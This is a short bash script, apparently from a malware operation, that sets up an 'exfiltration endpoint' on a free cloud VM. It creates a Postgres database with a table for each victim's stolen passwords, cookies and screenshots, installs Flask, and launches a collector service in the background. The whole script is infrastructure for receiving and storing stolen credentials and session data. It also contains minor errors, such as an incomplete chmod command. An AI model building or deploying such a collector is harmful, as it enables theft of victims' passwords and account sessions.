#!/bin/bash
# Oracle Cloud Always Free VM setup for exfiltration endpoint

# Create database
psql -U postgres -h localhost -d postgres -c "CREATE DATABASE exfil WITH OWNER = postgres ENCODING = utf8;"

# Connect to exfil database
psql -U postgres -h localhost -d exfil -c "
CREATE TABLE captures (
    id SERIAL PRIMARY KEY,
    victim TEXT,
    type TEXT,
    passwords JSONB,
    cookies JSONB,
    screenshot TEXT,
    ts TIMESTAMPTZ DEFAULT NOW()
);"

# Install Python dependencies
pip install flask psycopg2-binary python-base64

# The collector.py file goes in /app/collector.py
# Make it executable: chmod + /app/collector.py

# Start the service
nohup /app/collector.py > /var/log/collector.log 2>&1 &
